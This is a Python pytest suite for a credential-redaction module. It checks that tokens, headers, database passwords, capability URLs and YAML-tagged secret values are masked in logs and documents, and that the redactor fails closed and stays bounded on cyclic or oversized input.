"""Tests for centralized credential redaction helpers."""

from __future__ import annotations

import hashlib
import json
import random
import re
from collections import OrderedDict
from dataclasses import dataclass, is_dataclass
from types import SimpleNamespace
from typing import TYPE_CHECKING
from uuid import uuid4

import pytest
from pydantic import BaseModel, ConfigDict

from mindroom import redaction
from mindroom.constants import REDACTION_MAX_TEXT_INPUT_CHARS
from mindroom.egress_broker.env import broker_execution_env
from mindroom.egress_broker.tokens import TokenSigner, WorkerClaims
from mindroom.redaction import (
    REDACTED,
    REDACTION_FAILED,
    redact_config_text,
    redact_document_text,
    redact_log_event,
    redact_sensitive_data,
    redact_sensitive_text,
    redact_url_credentials,
    truncate_review_text,
)
from tests.cpu_budget_helpers import cpu_budget

if TYPE_CHECKING:
    from collections.abc import Callable


@pytest.mark.parametrize(
    ("name", "prefix", "length"),
    [
        ("MINDROOM_AGENT_CLI_TOKEN", "mrcli_", 43),
        ("MINDROOM_AGENT_CLI_WINDOW", "mrwin_", 32),
    ],
)
def test_agent_cli_secrets_are_redacted_without_a_bound_turn(name: str, prefix: str, length: int) -> None:
    """Mask env labels even for old values, and bare prefixed secrets even after a turn ends."""
    capability = prefix + "a" * length
    assert redact_sensitive_text(f"{name}=legacy-value") == f"{name}={REDACTED}"
    assert redact_sensitive_data({name: "legacy-value"}) == {name: REDACTED}
    assert redact_log_event(None, "info", {"event": "Tool ran", "output": capability})["output"] == REDACTED
    assert redact_sensitive_text(f"T{capability}") == f"T{REDACTED}"
    assert redact_sensitive_data(f"W{capability}.txt", token_placeholders={}) == "W⟦secret-1⟧.txt"


def test_agent_cli_bearer_is_redacted_before_an_embedded_token_pattern() -> None:
    """A token-like suffix must not leave the start of the CLI bearer visible."""
    bearer = "mrcli_" + "A" * 20 + "_sk-" + "B" * 19
    assert redact_sensitive_text(bearer) == REDACTED


def test_redact_sensitive_data_redacts_nested_dicts_lists_and_header_variants() -> None:
    """Nested values and case-insensitive header spellings should be redacted."""
    payload = {
        "headers": {
            "Authorization": "Bearer auth-secret",
            "COOKIE": "session=secret",
            "set-cookie": "session=secret",
            "X-Api-Key": "api-secret",
            "x-token": "token-secret",
            "x-amz-security-token": "security-token-secret",
            "authentication-info": "auth-info-secret",
            "www-authenticate": "Bearer challenge",
            "x-ratelimit-remaining-tokens": "99",
            "x-total-tokens": "100",
        },
        "tokens": [
            {"access_token": "access-secret"},
            {"apiToken": "api-token-secret"},
            {"refreshToken": "refresh-secret"},
            {"id-token": "id-secret"},
            {"client_secret": "client-secret"},
        ],
        "safe": {"name": "kept"},
    }

    assert redact_sensitive_data(payload) == {
        "headers": {
            "Authorization": REDACTED,
            "COOKIE": REDACTED,
            "set-cookie": REDACTED,
            "X-Api-Key": REDACTED,
            "x-token": REDACTED,
            "x-amz-security-token": REDACTED,
            "authentication-info": REDACTED,
            "www-authenticate": REDACTED,
            "x-ratelimit-remaining-tokens": "99",
            "x-total-tokens": "100",
        },
        "tokens": [
            {"access_token": REDACTED},
            {"apiToken": REDACTED},
            {"refreshToken": REDACTED},
            {"id-token": REDACTED},
            {"client_secret": REDACTED},
        ],
        "safe": {"name": "kept"},
    }


def test_redact_sensitive_data_redacts_oauth_callback_query_values_in_urls() -> None:
    """OAuth callback codes and state values should not survive inside logged URLs."""
    redacted = redact_sensitive_data(
        {
            "url": "https://example.test/api/oauth/google/callback?code=code-secret&state=state-secret&keep=1",
            "query_params": {"code": "code-secret", "state": "state-secret", "keep": "1"},
        },
    )

    assert redacted == {
        "url": "https://example.test/api/oauth/google/callback?code=***redacted***&state=***redacted***&keep=1",
        "query_params": {"code": REDACTED, "state": REDACTED, "keep": "1"},
    }


def test_redact_sensitive_text_redacts_sharepoint_tempauth_download_urls() -> None:
    """A pre-authenticated SharePoint download URL grants file access on its own, so its tempauth must not be logged."""
    line = 'HTTP Request: GET https://contoso-my.sharepoint.com/personal/a/_layouts/15/download.aspx?UniqueId=1&tempauth=v1.secret "HTTP/1.1 200 OK"'

    assert redact_sensitive_text(line) == (
        "HTTP Request: GET https://contoso-my.sharepoint.com/personal/a/_layouts/15/download.aspx"
        '?UniqueId=1&tempauth=***redacted*** "HTTP/1.1 200 OK"'
    )


def test_redact_sensitive_text_hides_openai_file_ids_in_http_logs() -> None:
    """HTTP logs report the cleanup status without retaining the temporary hosted file ID."""
    line = 'HTTP Request: DELETE https://api.openai.com/v1/files/file-example "HTTP/1.1 200 OK"'

    assert redact_sensitive_text(line) == (
        f'HTTP Request: DELETE https://api.openai.com/v1/files/{REDACTED} "HTTP/1.1 200 OK"'
    )


def test_redact_sensitive_text_redacts_personal_onedrive_download_paths_in_header_dumps() -> None:
    """A personal OneDrive download URL carries its credential in the path, also in httpcore's header logs."""
    line = (
        "receive_response_headers.complete return_value=(b'HTTP/1.1', 302, b'Found', "
        "[(b'Location', b'https://public.ch.files.1drv.com/y4mCAPABILITY/report.docx?psid=1')])"
    )

    redacted = redact_sensitive_text(line)

    assert "y4mCAPABILITY" not in redacted
    assert "https://public.ch.files.1drv.com/***redacted***" in redacted


def test_redact_sensitive_text_redacts_microsoft_graph_share_ids() -> None:
    """A Graph share ID is the base64 of a sharing link, which may grant access to anyone holding it."""
    line = (
        'HTTP Request: GET https://graph.microsoft.com/v1.0/shares/u!aHR0cHM6Ly9jb250b3Nv/driveItem "HTTP/1.1 200 OK"'
    )

    assert redact_sensitive_text(line) == (
        'HTTP Request: GET https://graph.microsoft.com/v1.0/shares/***redacted***/driveItem "HTTP/1.1 200 OK"'
    )


@pytest.mark.parametrize(
    "text",
    [
        "Agent Keys adds the user's API key or connected account on the wire.",
        "Services have neither an API key nor a connected account.",
        "An API key wins over a connected account.",
        "Your API keys are expiring soon: 1 API key for Acme.",
        "Send a bearer token with each request, as bearer tokens expire.",
        "permissions:\n  contents: read\n  id-token: write",
        "permissions:\n  id-token: Write",
        "permissions:\n  id-token: write  # federate the OIDC token",
        "Never give that job `id-token: write`, since any ref could run it.",
    ],
)
def test_redact_sensitive_text_keeps_prose_about_credentials(text: str) -> None:
    """Docs and tool results that talk about API keys keep their words, as Matrix shows them in tool previews."""
    assert redact_sensitive_text(text) == text


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("API key: hunter", f"API key: {REDACTED}"),
        ("Invalid API key hunter", f"Invalid API key {REDACTED}"),
        ("Authorization header Bearer hunter", f"Authorization header Bearer {REDACTED}"),
        ("Authorization: Bearer hunter", f"Authorization: Bearer {REDACTED}"),
        ("API key AbCdEfGhIjKlMnOp", f"API key {REDACTED}"),
        ("Bearer abcdefghIJKLmnop", f"Bearer {REDACTED}"),
        ("id-token: eyJhbGciOiJSUzI1NiJ9.e30.c2ln", f"id-token: {REDACTED}"),
        ("id-token: writeAbCdEf", f"id-token: {REDACTED}"),
        ("id_token=read eyJhbGciOiJSUzI1NiJ9.e30.c2ln", f"id_token={REDACTED}"),
    ],
)
def test_redact_sensitive_text_still_hides_credentials_spelled_like_words(text: str, expected: str) -> None:
    """A labeled value, an Authorization header, or a mixed-case run is a credential even without digits."""
    assert redact_sensitive_text(text) == expected


@pytest.mark.parametrize(
    "dsn",
    [
        "postgresql://journal_user:hunter2@db.example:5432/journal",
        "postgres://journal_user:hunter2@db.example/journal",
        "postgresql://journal_user@db.example:5432/journal?password=hunter2",
        "postgresql://db.example/journal?sslpassword=hunter2",
        "host=db.example dbname=journal user=journal_user password=hunter2",
    ],
)
def test_a_database_password_does_not_survive_any_of_its_spellings(dsn: str) -> None:
    """Userinfo credentials belong to the URI grammar, not to HTTP.

    A ``postgresql://`` DSN used to walk straight through, because the URL
    scan matched ``http`` and ``https`` only, so nothing ever looked at its
    userinfo. A password reaches a connection string through at least four
    different spellings and every one of them lands in the same logs.
    """
    redacted = redact_sensitive_text(dsn)

    assert "hunter2" not in redacted
    assert "db.example" in redacted, "an operator still has to be able to tell which server this was"


def test_a_scheme_carrying_no_credentials_is_left_alone() -> None:
    """Widening the scan must not start rewriting URLs that hold nothing secret."""
    assert redact_sensitive_text("postgresql://db.example:5432/journal") == "postgresql://db.example:5432/journal"


@pytest.mark.parametrize("prefix", ["", "123", "+.-", "123+.-", "prefix=", "λ"])
@pytest.mark.parametrize("scheme", ["https", "postgresql", "git+ssh"])
def test_url_redaction_preserves_text_before_a_credential_bearing_scheme(prefix: str, scheme: str) -> None:
    """A URL can follow digits or punctuation without losing its credential protection."""
    value = f"{prefix}{scheme}://user:hunter2@example.test/path"

    assert redact_sensitive_text(value) == f"{prefix}{scheme}://***@example.test/path"


def test_printed_proxy_settings_hide_the_token_in_the_proxy_user_name() -> None:
    """Worker proxies carry their token as the proxy URL user name, so printing the proxy settings must not show it."""
    broker_token = _minted_broker_token()
    proxy_token = _fake_token("", 32)
    broker_env = broker_execution_env(
        broker_url="http://broker:8768",
        token=broker_token,
        ca_pem="",
        placeholder_env={},
        extra_no_proxy_hosts=[],
    )
    printed = [
        *(f"{key}={value}" for key, value in broker_env.items()),
        f"HTTPS_PROXY=http://{proxy_token}:password@proxy:8080",
        f"* Proxy auth using Basic with user '{broker_token}'",
    ]

    redacted = redact_sensitive_text("\n".join(printed))

    assert broker_token not in redacted
    assert proxy_token not in redacted
    assert "HTTPS_PROXY=http://***@broker:8768" in redacted


def test_issued_token_redaction_masks_a_broker_token_embedded_in_text() -> None:
    """A tool can reveal an issued token without a label or whitespace before it."""
    token = _minted_broker_token()
    text = f"mrb1.example.com diagnostic: value=T{token}."
    expected = f"mrb1.example.com diagnostic: value=T{REDACTED}."
    assert redact_sensitive_text(text) == expected
    assert redaction.redact_issued_tokens(text) == expected


@pytest.mark.parametrize("name", ["mrb1.example.com", "mrb1.tar.gz", "mrb1.2.3"])
def test_dotted_names_that_start_like_a_broker_token_stay_visible(name: str) -> None:
    """Only the broker's real token shape is hidden, not a host, file, or version that starts with `mrb1.`."""
    assert redact_sensitive_text(f"fetch {name} now") == f"fetch {name} now"


@pytest.mark.parametrize("run", ["x" * 64_000, "9x" * 32_000], ids=["letters", "mixed"])
def test_url_redaction_does_not_rescan_every_suffix_of_non_url_text(run: str) -> None:
    """A long scheme-like run before a real URL must not occupy the GIL for seconds."""
    value = f"{run} https://example.test/path?token=synthetic-secret"
    with cpu_budget(1.0):
        redacted = redact_sensitive_data({"content": value})

    assert redacted == {"content": f"{run} https://example.test/path?token={REDACTED}"}


def test_redact_url_in_escaped_shell_command_keeps_json_arguments_valid() -> None:
    """URL redaction must not eat the backslash escaping the quote after the URL.

    Logged tool-call arguments are JSON-encoded strings; absorbing the trailing
    backslash of an escaped quote into the URL query re-encodes it to %5C and
    leaves a bare quote behind, corrupting the inner JSON.
    """
    command = 'curl -s \\"https://example.test/repos/demo/pulls?state=open&sort=updated&per_page=10\\" | head'
    arguments = json.dumps({"args": command})
    payload = {
        "messages": [
            {"role": "assistant", "tool_calls": [{"function": {"name": "run_shell_command", "arguments": arguments}}]},
        ],
    }

    redacted = redact_sensitive_data(payload)

    redacted_arguments = redacted["messages"][0]["tool_calls"][0]["function"]["arguments"]
    assert REDACTED in redacted_arguments
    parsed = json.loads(redacted_arguments)
    assert parsed["args"].startswith('curl -s \\"https://example.test/repos/demo/pulls?state=***redacted***')
    assert '\\" | head' in parsed["args"]


def test_redact_sensitive_data_redacts_bare_query_fragments_under_query_keys() -> None:
    """Raw callback query strings should be redacted when logged as structured fields."""
    redacted = redact_sensitive_data(
        {
            "query_string": "code=code-secret&state=state-secret&keep=1",
            "callback_query": "x_goog_signature=sig-secret&name=file",
            "nested": {"query_params": "access_token=access-secret&keep=1"},
        },
    )

    assert redacted == {
        "query_string": f"code={REDACTED}&state={REDACTED}&keep=1",
        "callback_query": f"x_goog_signature={REDACTED}&name=file",
        "nested": {"query_params": f"access_token={REDACTED}&keep=1"},
    }


def test_redact_sensitive_data_redacts_secret_assignments_inside_embedded_text_values() -> None:
    """Non-secret wrapper fields should not hide secret-looking text inside their values."""
    redacted = redact_sensitive_data(
        {
            "payload": '{"password":"pw-secret"}',
            "error": '{"api_key":"api-secret"}',
            "metadata": "token=tok-secret",
        },
    )

    assert redacted == {
        "payload": '{"password":"***redacted***"}',
        "error": '{"api_key":"***redacted***"}',
        "metadata": "token=***redacted***",
    }


def test_redact_sensitive_data_does_not_truncate_by_default() -> None:
    """Redaction should not drop non-secret debug data unless a caller asks for bounds."""
    long_text = "x" * 5000

    assert redact_sensitive_data({"message": long_text}) == {"message": long_text}


def test_redact_sensitive_data_supports_explicit_bounds_for_durable_tool_logs() -> None:
    """Callers with durable size budgets can opt into truncation separately from redaction."""
    redacted = redact_sensitive_data(
        {"message": "x" * 100, "items": [str(index) for index in range(4)]},
        max_string_length=20,
        max_collection_items=2,
        max_depth=6,
    )

    assert redacted == {
        "message": "xxxxx... [truncated]",
        "items": ["0", "1", "... [truncated]"],
    }


def test_redact_sensitive_data_redacts_secret_before_truncated_bound() -> None:
    """Bounded redaction should keep scanning far enough to redact text that can survive truncation."""
    redacted = redact_sensitive_data(
        {"message": "x" * 50 + " api_key=sk-test-secret " + "y" * 5000},
        max_string_length=120,
    )

    message = redacted["message"]
    assert isinstance(message, str)
    assert REDACTED in message
    assert "sk-test-secret" not in message
    assert len(message) <= 120


def test_redact_sensitive_data_tolerates_malformed_ipv6_url() -> None:
    """A URL-like token with an unbalanced IPv6 bracket must not crash redaction (ISSUE-230)."""
    redacted = redact_sensitive_data({"message": 'see <a href="http://[">x</a> for details'})

    message = redacted["message"]
    assert isinstance(message, str)
    assert "http://[" in message


def test_text_redaction_fails_closed_when_internal_redaction_raises(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A redaction bug must suppress output instead of escaping into application code."""

    def raise_redaction_error(_value: str, **_kwargs: object) -> str:
        raise RuntimeError

    monkeypatch.setattr(redaction, "_redact_secret_assignments", raise_redaction_error)

    assert redact_sensitive_text("password=hunter2") == REDACTION_FAILED
    assert redact_document_text("password=hunter2") == (REDACTION_FAILED, True)


def test_document_without_assignments_still_redacts_other_secret_forms() -> None:
    """Plain prose skips the assignment scan without skipping other redaction."""
    assert redact_document_text("Ordinary prose") == ("Ordinary prose", False)
    assert redact_document_text("Bearer abcdefghIJKLmnop") == (f"Bearer {REDACTED}", False)


def test_redact_log_event_fails_closed_when_structured_redaction_raises(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Structlog must receive a valid event even when the redactor itself fails."""

    def raise_redaction_error(*_args: object, **_kwargs: object) -> object:
        raise RuntimeError

    monkeypatch.setattr(redaction, "_redact_sensitive_data", raise_redaction_error)

    assert redact_log_event(None, "error", {"event": "failed", "password": "hunter2"}) == {
        "event": REDACTION_FAILED,
    }


def test_redact_sensitive_data_uses_generic_mapping_fallback_when_internal_redaction_raises(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A structured redaction bug must preserve mapping shape without claiming a log event."""

    def raise_redaction_error(*_args: object, **_kwargs: object) -> object:
        raise RuntimeError

    monkeypatch.setattr(redaction, "_redact_sensitive_data", raise_redaction_error)

    assert redact_sensitive_data({"command": "safe"}) == {
        "__redaction_failed__": REDACTION_FAILED,
    }


def test_redact_sensitive_data_bounds_cyclic_containers() -> None:
    """A cyclic log payload must produce finite output without raising RecursionError."""
    value: dict[str, object] = {}
    value["self"] = value

    redacted = redact_sensitive_data(value)

    assert len(json.dumps(redacted)) < 10_000


def test_redact_sensitive_data_bounds_cyclic_dataclasses_and_redacts_secret_fields() -> None:
    """Dataclass traversal must keep diagnostic fields without copying an unbounded cycle."""

    @dataclass
    class Diagnostic:
        label: str
        api_key: str
        nested: Diagnostic | None = None

    diagnostic = Diagnostic("request_failed", "synthetic-field-secret")
    diagnostic.nested = Diagnostic("nested_diagnostic", "synthetic-field-secret", diagnostic)

    result = redact_sensitive_data(diagnostic, max_depth=3)

    assert isinstance(result, dict)
    assert result["label"] == "request_failed"
    assert result["api_key"] == REDACTED
    assert result["nested"]["label"] == "nested_diagnostic"
    serialized = json.dumps(result)
    assert "synthetic-field-secret" not in serialized
    assert "[truncated]" in serialized
    assert len(serialized) < 1_000
    assert diagnostic.nested.nested is diagnostic


def test_redact_log_event_bounds_branching_dataclass_cycles() -> None:
    """One cyclic diagnostic must not expand exponentially at the default depth."""
    field_reads = 0

    @dataclass
    class Diagnostic:
        api_key: str
        left: Diagnostic | None = None
        right: Diagnostic | None = None

        def __getattribute__(self, name: str) -> object:
            nonlocal field_reads
            if name in {"api_key", "left", "right"}:
                field_reads += 1
                # Keep this regression safe even when cycle detection breaks.
                if field_reads > 100:
                    msg = "Test guard stopped unbounded dataclass traversal"
                    raise RuntimeError(msg)
            return object.__getattribute__(self, name)

    diagnostic = Diagnostic("synthetic-cycle-secret")
    diagnostic.left = diagnostic
    diagnostic.right = diagnostic

    result = redact_log_event(None, "warning", {"event": "request_failed", "response": diagnostic})

    assert result["event"] == "request_failed"
    assert field_reads < 100
    serialized = json.dumps(result)
    assert "synthetic-cycle-secret" not in serialized
    assert REDACTED in serialized
    assert REDACTION_FAILED not in serialized
    assert len(serialized) < 1_000


@pytest.mark.parametrize("structured_object", [False, True])
def test_redact_sensitive_data_preserves_shared_sibling_references(structured_object: bool) -> None:
    """An alias on a sibling path is not a cycle and keeps its own secret context."""

    @dataclass
    class Diagnostic:
        label: str
        api_key: str

    shared = (
        Diagnostic("request_failed", "synthetic-alias-secret")
        if structured_object
        else {"label": "request_failed", "api_key": "synthetic-alias-secret"}
    )

    result = redact_sensitive_data({"credentials": shared, "response": [shared]})

    assert result == {
        "credentials": {"label": REDACTED, "api_key": REDACTED},
        "response": [{"label": "request_failed", "api_key": REDACTED}],
    }


def test_redact_sensitive_data_preserves_dataclass_secret_label_context() -> None:
    """Declared sibling labels must still hide bare values after dataclass normalization."""

    @dataclass
    class Header:
        name: str
        value: str

    result = redact_sensitive_data({"headers": [Header("Authorization", "synthetic-bare-secret")]})

    assert result == {"headers": [{"name": "Authorization", "value": REDACTED}]}


def test_redact_log_event_redacts_dataclass_mapping_keys() -> None:
    """Dataclass keys made reachable by shallow traversal must not expose secrets."""

    @dataclass(frozen=True)
    class DiagnosticKey:
        api_key: str

    @dataclass
    class Diagnostic:
        values: dict[DiagnosticKey, str]

    result = redact_log_event(
        None,
        "warning",
        {
            "event": "request_failed",
            "response": Diagnostic({DiagnosticKey("synthetic-key-secret"): "diagnostic"}),
        },
    )

    assert result["event"] == "request_failed"
    serialized = json.dumps(result)
    assert "synthetic-key-secret" not in serialized
    assert REDACTED in serialized
    assert REDACTION_FAILED not in serialized


@pytest.mark.parametrize("custom_string", [False, True])
def test_redact_log_event_hides_dataclass_mapping_key_secret_context(custom_string: bool) -> None:
    """Structured key contents stay opaque, including bare values and custom displays."""

    @dataclass(frozen=True)
    class Header:
        name: str
        value: str

        def __str__(self) -> str:
            return self.value if custom_string else repr(self)

    @dataclass
    class Diagnostic:
        values: dict[Header, str]

    result = redact_log_event(
        None,
        "warning",
        {
            "event": "request_failed",
            "response": Diagnostic({Header("Authorization", "synthetic-bare-key-secret"): "diagnostic"}),
        },
    )

    assert result["event"] == "request_failed"
    serialized = json.dumps(result)
    assert "synthetic-bare-key-secret" not in serialized
    assert "Authorization" not in serialized
    assert list(result["response"]["values"].values()) == [REDACTED]
    assert REDACTION_FAILED not in serialized


@pytest.mark.parametrize("key_type", ["tuple", "model"])
@pytest.mark.parametrize("literal_first", [False, True])
@pytest.mark.parametrize("opaque_label", [False, True])
def test_redact_log_event_keeps_structured_keys_opaque_and_distinct(
    key_type: str,
    literal_first: bool,
    opaque_label: bool,
) -> None:
    """Opaque labels preserve entries without revealing safe-display key internals."""

    class SafeDisplayTuple(tuple[str, ...]):
        __slots__ = ()

        def __str__(self) -> str:
            return "diagnostic-key"

    class SafeDisplayModel(BaseModel):
        model_config = ConfigDict(frozen=True)
        value: str

        def __str__(self) -> str:
            return "diagnostic-key"

    secrets = ["synthetic-first-key-secret", "synthetic-second-key-secret"]
    keys = (
        [SafeDisplayTuple((secret,)) for secret in secrets]
        if key_type == "tuple"
        else [SafeDisplayModel(value=secret) for secret in secrets]
    )
    literal_key = f"<redacted structured key {1 if literal_first else 0}>"

    class LiteralDisplayKey:
        def __str__(self) -> str:
            return literal_key

    literal_input_key = LiteralDisplayKey() if opaque_label else literal_key
    entries: list[tuple[object, str]] = [(keys[0], "first"), (keys[1], "second")]
    if literal_first:
        entries.insert(0, (literal_input_key, "literal"))
    else:
        entries.append((literal_input_key, "literal"))

    result = redact_log_event(None, "warning", {"event": "request_failed", "response": dict(entries)})

    assert result["event"] == "request_failed"
    assert len(result["response"]) == 3
    assert set(result["response"].values()) == {"first", "second", "literal"}
    assert result["response"][literal_key] == "literal"
    serialized = json.dumps(result)
    assert all(secret not in serialized for secret in secrets)
    assert REDACTION_FAILED not in serialized


def test_redact_log_event_bounds_structured_key_label_collisions() -> None:
    """Invisible mapping entries must not cause unbounded label collision checks."""
    membership_checks = 0

    class GuardedMapping(dict[object, object]):
        def __contains__(self, key: object) -> bool:
            nonlocal membership_checks
            membership_checks += 1
            if membership_checks > 200:
                msg = "Test guard stopped unbounded label collision checks"
                raise RuntimeError(msg)
            return super().__contains__(key)

    @dataclass(frozen=True)
    class DiagnosticKey:
        label: str

    payload = GuardedMapping({DiagnosticKey("synthetic-key-canary"): "diagnostic"})
    payload.update({f"<redacted structured key {index}>": index for index in range(1_000)})

    result = redact_log_event(None, "warning", {"event": "request_failed", "response": payload})

    assert result["event"] == "request_failed"
    assert membership_checks < 200
    assert len(result["response"]) == 101
    assert result["response"]["__truncated__"] == "901 more items"
    assert "diagnostic" in result["response"].values()
    assert "synthetic-key-canary" not in json.dumps(result)


def test_redact_log_event_preserves_opaque_mapping_key_string_fallback() -> None:
    """Opaque keys must keep their existing string representation, not switch to repr."""

    class DiagnosticKey:
        def __str__(self) -> str:
            return "diagnostic-key"

        def __repr__(self) -> str:
            return "synthetic-opaque-key-secret"

    result = redact_log_event(None, "warning", {"event": "request_failed", "response": {DiagnosticKey(): "diagnostic"}})

    assert result == {"event": "request_failed", "response": {"diagnostic-key": "diagnostic"}}
    assert "synthetic-opaque-key-secret" not in json.dumps(result)


def test_redact_log_event_bounds_large_collections(monkeypatch: pytest.MonkeyPatch) -> None:
    """One oversized event must not make the logging processor walk every item."""
    context_label_checks = 0
    original_is_context_secret_label_key = redaction._is_context_secret_label_key

    def count_context_label_checks(value: object) -> bool:
        nonlocal context_label_checks
        context_label_checks += 1
        return original_is_context_secret_label_key(value)

    monkeypatch.setattr(redaction, "_is_context_secret_label_key", count_context_label_checks)
    event: dict[str, object] = {"value": "hunter2"}
    event.update({f"field_{index}": index for index in range(1_998)})
    event["name"] = "password"

    redacted = redact_log_event(None, "info", event)

    assert len(redacted) == 101
    assert redacted["__truncated__"] == "1900 more items"
    assert redacted["value"] == REDACTED
    assert context_label_checks == 0


def test_redact_sensitive_text_fails_closed_on_oversized_unbounded_input() -> None:
    """Unbounded callers must not make redaction scan arbitrarily large text."""
    value = "ordinary diagnostic text " * 100_000

    assert redact_sensitive_text(value) == REDACTION_FAILED


def test_document_redaction_has_a_separate_input_limit() -> None:
    """Only bounded document callers can scan text beyond the ordinary redaction limit."""
    value = "A plain line.\n".ljust(REDACTION_MAX_TEXT_INPUT_CHARS + 1, "x")
    at_text_limit = value[:-1]
    assert redact_sensitive_text(at_text_limit) == redact_config_text(at_text_limit) == at_text_limit
    assert redact_sensitive_text(value) == redact_config_text(value) == REDACTION_FAILED
    assert redact_document_text(value) == (value, False)
    assert redact_document_text(value, max_input_chars=len(value)) == (value, False)
    assert redact_document_text(value, max_input_chars=len(value) - 1) == (REDACTION_FAILED, True)
    assert redact_document_text("", max_input_chars=-1) == (REDACTION_FAILED, True)


def test_document_redaction_does_not_confuse_literal_failure_marker_with_an_error() -> None:
    """The failure flag describes the operation, not the output text."""
    assert redact_document_text(REDACTION_FAILED) == (REDACTION_FAILED, False)


@pytest.mark.parametrize("header", ["|-", ">2+", "|+2 # folded value", "&example !!str >-"])
def test_document_redaction_withholds_yaml_block_scalars_under_sensitive_keys(header: str) -> None:
    """Without a reliable document boundary, withhold the scalar and flag missing evidence."""
    body = "\r\n  example value\r\nother: trailing text\r\n"
    text = f'  "password": {header}{body}'
    assert redact_document_text(text) == (f'  "password": {REDACTED}', True)
    legacy = text if header.startswith("&") else f'  "password": {REDACTED}{body}'
    assert redact_sensitive_text(text) == redact_config_text(text) == legacy


@pytest.mark.parametrize(
    ("text", "prefix", "suffix"),
    [
        ("password: !mysecret\nnext: ok", "password: ", "\nnext: ok"),
        ("password: !first&second", "password: ", ""),
        ("password: !first&second\r\nnext: ok", "password: ", "\r\nnext: ok"),
        ('  password: !tag\r  "next": ok', "  password: ", '\r  "next": ok'),
        ("password: !tag\r\n", "password: ", "\r\n"),
        ("```yaml\npassword: !tag\n```  \nKeep", "```yaml\npassword: ", "\n```  \nKeep"),
        ('{"password":!mysecret}', '{"password":', "}"),
        ('{"password":&a "secret"}', '{"password":', "}"),
        ('{"password":!str "secret"}', '{"password":', "}"),
        ('password: &shared "secret"\nnext: ok', "password: ", "\nnext: ok"),
        ("password: &a 'secret'", "password: ", ""),
        ('{password: &a !str "sec\\"ret" \t, next: ok}', "{password: ", " \t, next: ok}"),
        ('password: !str &a "secret" \t# comment\nnext: ok', "password: ", " \t# comment\nnext: ok"),
        ('password: !!str "secret" # note\u2028next: ok', "password: ", " # note\u2028next: ok"),
        ("password:#not-a-comment\nnext: ok", "password:", "\nnext: ok"),
        ("password= # not YAML\nnext: ok", "password= ", "\nnext: ok"),
    ],
)
def test_document_redaction_preserves_the_suffix_after_a_complete_value(text: str, prefix: str, suffix: str) -> None:
    """A complete mask neither leaks token punctuation nor consumes following document text."""
    assert redact_document_text(text) == (prefix + REDACTED + suffix, False)


@pytest.mark.parametrize(
    ("prefix", "tail"),
    [
        ("password: ", "# comment\n  |-\n  secret\nnext: ok"),
        ("password: ", "&a # comment\n  secret\nnext: ok"),
        ("password: ", "&shared\n  |-\n    secret\nnext: ok"),
        ("password: ", "&a   \n  secret"),
        ("password: ", "!str \r\n  |-\r\n    secret\r\nnext: ok"),
        ("password: ", "&a !str\n  secret\nnext: ok"),
        ("password: ", "!str\n\nnext: ok"),
        ("password: ", "!tag # note\nnext: ok"),
        ("password: ", "!tag\n--- # next document\nKeep"),
        ("password: ", "!tag\n...\nKeep"),
        ("password: ", '&shared "secret"\x85next: ok'),
        ('{"password":', "!tag}\u2028hunter2"),
        ("notes\u2028password: ", "!tag\nnext: ok"),
        ("password: ", "!str\nsecret\nnext: ok"),
        ("password: ", "!str\n- secret\nnext: ok"),
        ("password: ", "!str\n-"),
        ("  password: ", "!tag\n    child: secret\nnext: ok"),
        ("\tpassword: ", "!tag\nnext: ok"),
        ("  password: ", "!tag\n\tnext: ok"),
        ("  password: ", "!tag\n    ```\nnext: ok"),
        ("  password: ", "!tag\n  ~~~yaml\nnext: ok"),
        ("  password: ", "!tag\n  ~~~\nKeep"),
        ("  password: ", "!tag\n  ---not-a-marker\nnext: ok"),
        ("{\n  password: ", "!tag\n  ---\n  secret}\nnext: ok"),
        ("{\n  password: ", "!tag\n  ...\n  secret}\nnext: ok"),
        ("{\n  password: ", "!tag\n  ~~~\n  secret}\nnext: ok"),
        ("{\n  password: ", "!!str\n~~~\n  example-value\n}"),
        ("````yaml\n{\npassword: ", "!str\n``\nsecret}"),
        pytest.param(
            "notes: |\n  ~~~yaml\npassword: ",
            "!!str\n  ~~~\n  example-value\nnext: ok",
            id="block-scalar-fence",
        ),
        pytest.param(
            "```yaml\nouter: {\n  note: 'ok',\n  password: ",
            "!!str\n  first\n  ```\n  example-value\n}\n```",
            id="fence-shaped-line-in-flow-scalar",
        ),
        pytest.param(
            "notes: |\n  ```yaml\n  Example: 'tis just text\nservice: {\n  note: 'ok',\n  password: ",
            "!!str\n  ~~~\n  example-value\n}",
            id="untracked-fence-after-block-scalar-apostrophe",
        ),
        pytest.param(
            "~~~yaml: |\n  Example: 'tis just text\nservice: {\n  note: 'ok',\n  password: ",
            "!!str\n  # a YAML comment\n~~~\n  example-value\n}",
            id="tilde-prefixed-yaml-key-is-not-a-fence",
        ),
        ("~~~yaml\npassword: ", "!tag\n~~~~\nKeep"),
        ("~~~yaml\n{password: ", "!tag\n~~~~\nKeep"),
        ("~~~yaml\n{\npassword: ", "!str\n\t~~~\nsecret}"),
        ("{\npassword: ", "!!str\nsecret}"),
        ("{password: ", "!str\r\n# comment\r\nsecret}"),
        ("[{password: ", "&a }, {next: ok}]"),
        ('{"password":', "!str &a }"),
        ('"password": ', "!tag}secret"),
        ("password: ", "!<unsupported&secret>\nnext: ok"),
        ("password: ", "!unsupported%tag\nnext: ok"),
        ("password: ", "&a first\n \t\n  second\nnext: ok"),
        ("password: ", "&a it's a secret"),
        ("password: ", "!mysecret word"),
        ("{password: ", '&a first, token: "before\nafter", next: ok}'),
        ("password: ", '&a "unclosed\nnext: ok'),
        ("password: ", '&a "before\\\nafter"\nnext: ok'),
        ("password: ", "&a 'before\u2028after'\nnext: ok"),
        ("password: ", "&a 'it''s secret'\nnext: ok"),
        ("password: ", '&a "secret" trailing text\nnext: ok'),
        ("password: ", "&a [secret]\nnext: ok"),
        ("password: ", "!str {\n  secret\n}\nnext: ok"),
        ("password: ", "!str *alias\nnext: ok"),
        ("password: ", '&a &b "secret"\nnext: ok'),
        ("password: ", '!a !b "secret"\nnext: ok'),
        ("password: ", '!str &a &b "secret"\nnext: ok'),
        ("password: ", "&a \t"),
        ("password: ", "!str \t"),
    ],
)
def test_document_redaction_withholds_ambiguous_yaml_values(prefix: str, tail: str) -> None:
    """If a decorated value has no definite end, mask everything from its first property onwards."""
    assert redact_document_text(prefix + tail) == (prefix + REDACTED, True)


